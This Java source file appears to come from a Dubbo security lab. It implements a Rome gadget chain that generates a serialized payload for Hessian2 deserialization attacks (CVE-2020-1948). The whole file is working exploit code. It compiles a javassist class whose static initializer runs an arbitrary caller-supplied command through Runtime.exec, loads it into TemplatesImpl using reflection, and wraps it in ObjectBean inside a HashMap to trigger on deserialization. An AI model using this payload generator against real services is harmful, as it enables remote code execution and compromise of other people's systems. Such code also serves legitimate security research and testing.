package org.dubbo.sec.lab.common.payload;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.ObjectBean;
import javassist.ClassPool;
import javassist.CtClass;

import javax.xml.transform.Templates;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;

/**
 * Rome gadget chain: ObjectBean -> ToStringBean -> TemplatesImpl
 * Used for Hessian2 deserialization exploits (CVE-2020-1948).
 * Hessian2 triggers ObjectBean.toString() during HashMap.put() deserialization.
 */
public class RomeGadget implements GadgetChain {

    @Override
    public byte[] getPayload(String command) throws Exception {
        TemplatesImpl templates = createTemplatesImpl(command);

        ObjectBean delegate = new ObjectBean(Templates.class, templates);
        ObjectBean root = new ObjectBean(ObjectBean.class, delegate);

        HashMap<Object, Object> map = new HashMap<>();
        map.put(root, "value");

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(map);
        oos.close();
        return baos.toByteArray();
    }

    private TemplatesImpl createTemplatesImpl(String command) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass cc = pool.makeClass("RomeExploit" + System.nanoTime());
        cc.setSuperclass(pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet"));
        cc.makeClassInitializer().insertBefore(
            "java.lang.Runtime.getRuntime().exec(\"" + command.replace("\"", "\\\"") + "\");");
        byte[] bytecode = cc.toBytecode();

        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_bytecodes", new byte[][]{bytecode});
        setField(templates, "_name", "rome");
        setField(templates, "_tfactory", new TransformerFactoryImpl());
        return templates;
    }

    private void setField(Object obj, String name, Object value) throws Exception {
        Field f = obj.getClass().getDeclaredField(name);
        f.setAccessible(true);
        f.set(obj, value);
    }

    @Override
    public String getName() { return "Rome"; }

    @Override
    public boolean isAvailable() {
        try {
            Class.forName("com.sun.syndication.feed.impl.ObjectBean");
            Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
            Class.forName("javassist.ClassPool");
            return true;
        } catch (ClassNotFoundException e) {
            return false;
        }
    }
}
